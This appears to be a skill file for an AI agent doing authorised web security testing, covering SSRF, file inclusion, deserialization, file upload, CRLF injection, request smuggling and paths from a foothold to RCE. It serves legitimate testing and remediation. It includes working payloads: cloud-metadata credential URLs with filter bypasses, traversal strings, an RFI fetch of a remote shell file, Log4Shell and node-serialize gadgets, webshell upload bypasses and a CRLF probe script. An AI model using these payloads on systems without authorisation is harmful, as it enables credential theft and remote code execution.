---
name: web-server-side
description: >-
  Hunt server-side request and processing flaws: SSRF (blind, cloud metadata, filter
  bypasses), LFI/path traversal, insecure deserialization, malicious file upload, file
  processors (ImageMagick, Ghostscript, ExifTool), CRLF/header injection, request
  smuggling and host-header injection, plus a map from any foothold to RCE. Use when a
  server fetches a URL, reads a file by name, deserializes input, accepts or converts
  uploads, sits behind a reverse proxy, copies input into a response header or
  redirect, or when you hold a bug or a leaked key and want RCE. Cache bugs are in
  `web-cache`; SQLi/cmdi/SSTI/XXE are in `web-injection`; browser-side bugs are in
  `web-client-side`.
---

# Web Server-Side Request & Processing

The server acts on attacker input by making a request, reading a file,
reconstructing an object, storing a file, or parsing an HTTP stream. Run
`methodology` first — blind classes here are **OOB or it didn't happen**, and
nothing destructive runs on production.

---

## SSRF (server-side request forgery)

**Detect** — any parameter that is a URL, hostname, or fetched reference: image/
avatar import, webhook, link preview, PDF/screenshot generator, `url=`/`next=`/
`dest=`/`callback=`, XML/SVG (→ `web-injection` XXE), file-fetch, SSO metadata URL.

**Blind first, always via OOB:**
```
value = http://<OAST>.oast.fun/ssrf.<unique-tag>   → callback = SSRF confirmed
```
**Then, only via a confirmed channel, escalate to cloud metadata:**
```
AWS IMDSv1:  http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
AWS IMDSv2:  needs PUT token — chain only if the fetch allows setting X-aws-ec2-metadata-token
GCP:         http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
             (header Metadata-Flavor: Google)
Azure:       http://169.254.169.254/metadata/instance?api-version=2021-02-01  (header Metadata: true)
```
**Bypasses** when a filter blocks `169.254.169.254`/internal ranges:
```
redirect-follow to an attacker 302 → internal; DNS rebinding (TTL-0 host);
http://allowed.com@169.254.169.254 (the real host is what comes AFTER the @);
http://[::ffff:169.254.169.254] ; decimal http://2852039166 (= 169.254.169.254),
http://2130706433 (= 127.0.0.1) ; hex http://0xa9fea9fe ; octal; http://127.0.0.1.nip.io;
gopher:// → Redis/other line protocols; file:// (only if confirmed).
```
Proof = internal data returned or credentials retrieved — a bare DNS ping with no
internal access is Low/rejected. SSRF→cloud-metadata→IAM creds = Critical.

## File inclusion & path traversal (LFI/RFI)

```
../../../../etc/passwd          ..%2f..%2f..%2fetc%2fpasswd      ....//....//etc/passwd
..%252f (double-encode)         /etc/passwd%00 (null, legacy)    C:\windows\win.ini
# PHP wrappers / filter-chain RCE (no upload needed):
php://filter/convert.base64-encode/resource=config.php
php://filter/<iconv filters>/resource=php://temp   (builds PHP code from filters alone, for
                               include/require; tool: php_filter_chain_generator)
data://text/plain;base64,<payload>     expect://id     zip:// / phar:// (deser trigger)
# log poisoning → RCE: inject PHP into User-Agent/access log, then include the log
# RFI (needs allow_url_include): ?page=http://OAST/shell.txt
```
Blind/OOB LFI confirmation when content isn't reflected. Read = High; RCE (filter
chain / log poison / wrapper) = Critical. FP discipline: a 500 is not a read —
show file contents.

## Insecure deserialization

Fingerprint the format, then gadget-chain (RCE almost always Critical):
```
Java:   rO0 / AC ED 00 05 base64/bytes;  ysoserial CommonsCollections/etc;  Log4Shell
        ${jndi:ldap://OAST/x} in any logged field (CVE-2021-44228)
PHP:    O:8:"..." object-injection → phpggc gadget; also phar:// metadata deser (PHP < 8.0)
Python: pickle.loads → __reduce__ RCE;  stack trace shows `pickle`/`cPickle`
.NET:   BinaryFormatter / Json.NET TypeNameHandling;  ViewState (→ framework notes)
Ruby:   Marshal.load → gadget
Node:   node-serialize (every version, CVE-2017-5941): marker _$$ND_FUNC$$_ in JSON, often
        inside a base64 cookie. The last () is what makes it run:
        {"x":"_$$ND_FUNC$$_function(){require('dns').lookup('<tag>.OAST',()=>{})}()"}
        also serialize-to-js 0.5.0, cryo 0.0.6, seroval < 1.4.1 (CVE-2026-23737),
        js-yaml < 4 load() with !!js/function; React Server Components → `web-framework-bugs`
```
**Confirm non-destructively first** (OOB callback from an inert gadget), then
hand the full RCE PoC to a human if the program requires caution. Don't auto-run
destructive gadgets on production.

## Malicious file upload

Detect: any `/upload`, `/avatar`, `/profile-picture`, `/attachment`, `/import`,
document/image processor. Goal: RCE (webshell), stored XSS (SVG/HTML), SSRF/XXE
(SVG/DOCX), or traversal.

| Bypass | Technique |
|---|---|
| double extension | `shell.php.jpg` (server checks last ext only) / `shell.jpg.php` |
| magic bytes | prepend `GIF89a`/PNG header to a PHP file |
| content-type | set `Content-Type: image/png` on a script |
| case / alt ext | `.pHp`, `.php5`, `.phtml`, `.asp;.jpg`, `.svg`, `.xhtml` |
| `.htaccess` | upload one enabling execution of an innocuous extension |
| null byte | `shell.php%00.jpg` (legacy) |
| SVG/HTML | `<svg><script>…</script>` → stored XSS; SVG with XXE DTD |
| DOCX/XLSX | embedded XXE in `document.xml` |
| zip slip | `../../../../var/www/shell.php` inside an archive |
| polyglot | valid-image + valid-script in one file |
Validate: request the uploaded file directly and prove execution (`whoami`) for
RCE, or the payload firing for XSS. A stored file that's never served/executed
isn't RCE.

### File processors (your upload is resized, previewed or converted)

Here the bug is in the tool that opens the file, not in where the file is stored. Look for
thumbnails, PDF previews, avatar resize, document or invoice import, metadata removal.

| Tool | Reached by | Known bugs |
|---|---|---|
| Ghostscript | PS, EPS, PDF; also through ImageMagick, Pillow, LibreOffice, CUPS | CVE-2026-125396 (before 10.08.0), CVE-2024-29510 (9.50–10.03.0), CVE-2023-36664 (before 10.01.2). All get past the `-dSAFER` sandbox → RCE |
| ImageMagick | any image resize | CVE-2016-3714 ImageTragick (before 6.9.3-10 / 7.0.1-1) → RCE. CVE-2022-44268 (7.1.0-49) → file read only |
| ExifTool | reading or removing metadata | CVE-2021-22204 (7.44–12.23) → RCE from DjVu metadata |
| Next.js image optimizer | `/_next/image` | → `web-framework-bugs` |

**The extension does not matter.** ImageMagick looks at the content: SVG or PostScript saved as
`photo.jpg` is still opened as SVG or PostScript, so an extension filter alone does not help.

**Safe first check:** upload this PostScript (also try it renamed to `.jpg`). If the preview shows
`GPL Ghostscript 10071`, Ghostscript opened your file and its version is 10.07.1:
```
%!PS
/Helvetica findfont 40 scalefont setfont 50 400 moveto
product show ( ) show revision 20 string cvs show showpage
```
For CVE-2022-44268, upload a PNG with a `tEXt` chunk `profile` = `/etc/hostname`, download the resized
image, and look for hex under `Raw profile type` in `identify -verbose`.
An old version is a lead, not proof: Linux distributions fix bugs without changing the version number.
Most of these exploits corrupt memory, so ask the program before you send one.

## CRLF / header injection

`\r\n` (`%0d%0a`) ends a header line. If your value is copied into a header without removing it, you
can add your own headers, and with two in a row (`%0d%0a%0d%0a`) you start the body. Two different bugs:

| | Response side | Request side |
|---|---|---|
| Your value lands in | a header sent to the **browser** | the request a proxy sends to its **back-end** |
| Gives | cookie fixation, XSS, cache poisoning | request smuggling, other users' responses |

**Where to look:** `returnUrl`/`next` → `Location`; language or theme → `Set-Cookie`; file name →
`Content-Disposition`; an echoed request id. Also the **path itself** on http→https, `www` and
trailing-slash redirects: this is often an nginx mistake, so the app being safe does not matter.

**Nginx, tested on 1.31.11** (you see this only with source or a leaked config):

| Injectable | Safe |
|---|---|
| `$uri` or `$document_uri` in `return`, `add_header`, `proxy_pass`, `proxy_set_header` (nginx decodes it) | `$request_uri`, `$arg_x` (stay encoded), `rewrite … redirect` |
| a capture that can match a newline, `([^/]*)`, used as `$1` in `return` | `([^/\s]*)`. `(.*)` stops at `\n` but still lets a bare `\r` through |

PHP `header()` and Node `setHeader()` refuse CR and LF, and Go turns them into spaces. On those stacks
test the proxy in front, not the app. Python's `http.server` accepts them.

**Detect, response side** (put `INJ` where your value goes):
```bash
U='https://target.tld/login?returnUrl=/INJ'; M="zq$RANDOM"
for nl in %0d%0a %0a %0d %250d%250a %E5%98%8D%E5%98%8A; do
  out=$(curl -s -m 10 --http1.1 --path-as-is -D- -o /dev/null "${U/INJ/x$nl$M:1}"); rc=$?
  hit=no; grep -qi "^$M:" <<<"$out" && hit=YES
  [ $rc = 8 ] && hit="MAYBE: raw CR came back, look in Burp"
  printf '%-20s %s\n' "$nl" "$hit"
done
```
- `YES` = your header is on its own line. The text inside the `Location` value is **not** a finding.
- curl refuses a bare `\r` (exit code 8), so most scripts miss it. Chrome accepts it as a new header line.
- `%E5%98%8D%E5%98%8A` works where the server keeps only the low byte of each character.
- If `%0d%0a` is blocked, try `%0a` alone: some filters only look for the pair.

**From header to impact, response side:**

1. **`Set-Cookie` → session fixation → account takeover.** Works on a redirect. All three must be true:
   the server accepts an ID **it did not create** (if not, get a real one by visiting logged out), the
   ID **stays the same after login**, and your header is set **before** login. If it is set after login,
   you only move the victim into *your* session: that is login CSRF, not takeover.
   Proof: browser 1 opens the link and logs in with your test account; browser 2, with only that cookie,
   is logged in. Control: the same cookie before the login is **not** logged in.
2. **Fixation fails? Cookie tossing.** Add `Domain=target.tld; Path=/one/path` so your session is used on
   that path only. The victim's upload, card or OAuth link then lands in your account. A subdomain is
   enough. Also try a CSRF cookie that the app compares with a form field.
3. **Body → XSS.** On a normal page: `%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>…`. The last
   `Content-Type` wins. An earlier `Content-Length` cuts your payload.
4. **XSS on a redirect.** The browser follows `Location` and never shows your body, unless:

   | Trick | Chrome 157 | Firefox 140 |
   |---|---|---|
   | Empty `Location:` (your value is the **whole** header, so start with `%0d%0a`) | runs | no |
   | `Location: ws://x/` or `resource://x/` | no | runs |
   | No `Location` at all | runs | runs |
   | A second `Location`, a bad port, a broken URL | no | no |

   On Cloudflare, `CDN-Cache-Control: private="Location"` can remove `Location` for you (2026 research).
5. **CSP:** a CSP header **after** your injection falls into the body and is ignored. **Before** it, the CSP
   still applies. With `script-src 'self'`, load a second injected URL as the script: give it
   `Content-Type: text/javascript` and a `Content-Length` equal to your code.
6. **CORS headers** (`Access-Control-Allow-Origin` + `-Credentials`) help only on a `200` with private data.
7. **Cached response** → stored for other users → `web-cache` (its safety rules apply).

**Detect, request side.** Add **one** header that the back-end must refuse, and compare with a control:

| Path you send | Back-end answers | Control (must look normal) |
|---|---|---|
| `/x%20HTTP/1.1%0d%0aExpect:%20x%0d%0aZ:%20` | 417 (Node) | `Zxpect` |
| `/x%20HTTP/13.37%0d%0aZ:%20` | 505 (nginx), 400 (Node) | `HTTP/1.1` |
| `/x%20HTTP/1.1%0d%0aTransfer-Encoding:%20x%0d%0aZ:%20` | 501 (nginx) | `Zransfer-Encoding` |

The error for the probe **and** a normal answer for the control = injection. The last `Z:` swallows the
rest of the line, so it stays one request.

**Stop here on a live site.** A second `%0d%0a%0d%0a` makes two requests out of one. The extra response goes
to some other user: researchers logged real customers into their own test session this way. Report the
probe and control pair, explain that it leads to request smuggling, and ask the program before any split.
Tools for a lab: `t0xodile/crlf-powered-desync-scanner` (Burp), `turtlesec-software/crlf-desyncs`
(nuclei templates and practice labs).

**Same bug, other places:** a contact or invite form (`%0d%0aBcc:%20you@…` in name or subject; send only to
your own mailbox), and SSRF where the server's HTTP client lets CRLF through (adds headers, for example
the IMDSv2 token header).

## HTTP request/response desync family

**Request smuggling** — front-end and back-end disagree on message boundaries:
```
CL.TE / TE.CL      Content-Length vs Transfer-Encoding disagreement (classic)
H2.CL / H2.TE      HTTP/2 downgrade smuggling into an HTTP/1.1 back-end
```
Detect with Burp **HTTP Request Smuggler** / `smuggler.py` / `h2csmuggler`, using the
**time-delay** technique: **your own** request hangs, because the back-end waits for bytes
that never arrive. No other user should be touched.
1. Send the CL.TE probe first. Send the TE.CL probe only if CL.TE finds nothing: on a CL.TE
   server the TE.CL probe can break another user's request.
2. A delay is only a signal. Confirm with a **differential response**: send the attack request,
   then at once your own normal request on a *different* connection. It must get the changed
   answer (for example a 404).
3. If another user's request is hit instead of yours, stop testing.

Impact: cache poisoning for other users, credential capture via smuggled `X-Forwarded-*`,
auth bypass to internal paths → High/Critical on CDN+origin stacks.

**Web cache deception and poisoning** have their own skill: `web-cache`. Host-header
poisoning that reaches app logic but isn't cached is covered here, below.

**Host-header injection:**
```
password-reset poisoning → reset link uses attacker Host → ATO (chain in web-auth)
routing SSRF: Host selects upstream → internal/metadata
X-Original-URL / X-Rewrite-URL path override → ACL bypass
OAuth issuer / absolute-URL-in-email poisoning
Duplicate/whitespace Host, X-Forwarded-Host
```
High/Critical when it reaches ATO or mass cache poisoning; header-absence alone is
not a finding.

## From a foothold to RCE (you have X, try Y)

Stop at the smallest proof: a math result, a random string, `id`, or one OOB callback. No shells and
no persistence. Ask the program before anything that writes files, changes settings or corrupts memory.

| You have | Try next | Works when |
|---|---|---|
| PHP `include`/`require` with your path | filter chain that builds PHP code, no upload needed (LFI section) | you control the whole path, so `php://` works |
| PHP file read only (`file_get_contents`) | CNEXT, CVE-2024-2961 | `php://filter` works, PHP 7.0–8.3.7, unpatched glibc 2.39 or older. Corrupts memory: ask first |
| Any file read | secret keys (next table), `.env`, `/proc/self/environ`, deploy files | the web user can read them |
| File upload or file write | a file the server runs or loads: script in the web root, template, `.htaccess`, `web.config` | you control name and folder. Remove your test file after |
| A tool converts your upload | file processors (above) | old version |
| SSRF | internal services that run code without login: Docker API `:2375`, Jenkins `/script`, kubelet `:10250`, PHP-FPM `:9000` and Redis `:6379` through `gopher://` | show reach with a read-only page such as Docker `/version`. Redis 7+ blocks the old `CONFIG SET dir` trick by default |
| SQL injection | PostgreSQL `COPY … FROM PROGRAM`; SQL Server `xp_cmdshell`; MySQL `INTO OUTFILE` | superuser or `pg_execute_server_program`; `sysadmin`; `FILE` right + `secure_file_priv` + writable web root. Read the privilege first |
| Your value inside a command's arguments | argument injection → `web-injection` | the value can start with `-` |
| `{{7*7}}` → `49`, rendered by the server | engine payload → `web-injection` | the engine is known |
| Server-side prototype pollution | `child_process` gadget → `api-discovery-testing` | Node.js spawns a process later |
| Admin access you should not have | features that run code by design: plugin or theme upload, template editor, job scheduler, script console | the access bug is the finding, RCE raises its impact |

**A leaked key can mean RCE, not only a forged session:**

| Key | RCE when | Tool |
|---|---|---|
| Laravel `APP_KEY` | `SESSION_DRIVER=cookie`, or the app calls `decrypt()` on your input | `phpggc` + `laravel-crypto-killer` |
| Rails `secret_key_base` | cookie serializer is `:marshal` or `:hybrid` (default until `load_defaults 7.0`, but many apps set `:json`) | — |
| Django `SECRET_KEY` | signed-cookie sessions **and** `PickleSerializer` (removed in Django 5.0) | — |
| ASP.NET `machineKey` | forged ViewState → `web-framework-bugs` | `ysoserial.net` |
| Flask `SECRET_KEY` | never by itself: sessions are JSON. Forge a user → `web-auth-access-control` | `flask-unsign` |

`badsecrets --url <page> --passive-only` checks cookies and ViewState against known leaked keys.

---

## Validation gates

| Class | Proof |
|---|---|
| SSRF | internal data / cloud creds returned (not a bare DNS ping) |
| LFI | file contents shown (enough on its own); RCE path only if you claim RCE |
| deserialization | OOB callback / command output from the gadget |
| upload | direct request executes the file / XSS fires |
| file processor | harmless command output or OOB callback; a version number alone is only a lead |
| CRLF, response side | your header on its own line in the raw response **and** one impact: two-browser fixation, or XSS in a real browser (name the browser) |
| CRLF, request side | back-end error for the probe **and** a normal answer for the control |
| smuggling | delay on your own request **and** a differential response on your own follow-up request |
| host-header | reset email / cached response uses the injected host |

## Remediation (concise)

SSRF: allow-list egress destinations, block link-local/RFC1918, pin DNS, require
IMDSv2, strip redirects. LFI: canonicalize + allow-list paths, no user input to
`include`. Deserialization: don't deserialize untrusted data; use safe formats /
allow-listed types. Upload: validate type server-side by content, store outside
webroot, randomize names, serve with a non-executing content-type. File processors: keep
them updated, run them in a sandbox without network, turn off PS/EPS/PDF if not needed.
CRLF: reject CR and LF in every header value, use `$request_uri` instead of `$uri` in nginx, exclude `\s`
in captures, and create a new session ID at login. Desync: normalize on one parser, reject ambiguous CL/TE, use an absolute configured
hostname not the Host header.

## Handoffs

- Interpreter injection (SQLi/SSTI/XXE/cmdi) → `web-injection`.
- Cache deception, cache poisoning, cache-key flaws → `web-cache`.
- Next.js, Spring, Laravel and ASP.NET RCEs by version → `web-framework-bugs`.
- The ATO chain a reset-poisoning or SSRF-to-token enables → `web-auth-access-control`.
- Session fixation after a CRLF `Set-Cookie` → `web-auth-access-control` (section D).
- Client-side cache/redirect interplay, CSRF → `web-client-side`.
- Cloud-metadata creds, once obtained, are an IAM problem (out of this library's
  three-domain scope) — report the SSRF→creds chain itself as the finding.
- Verify-or-kill, OOB gate → `methodology`. Write-up → `reporting`.
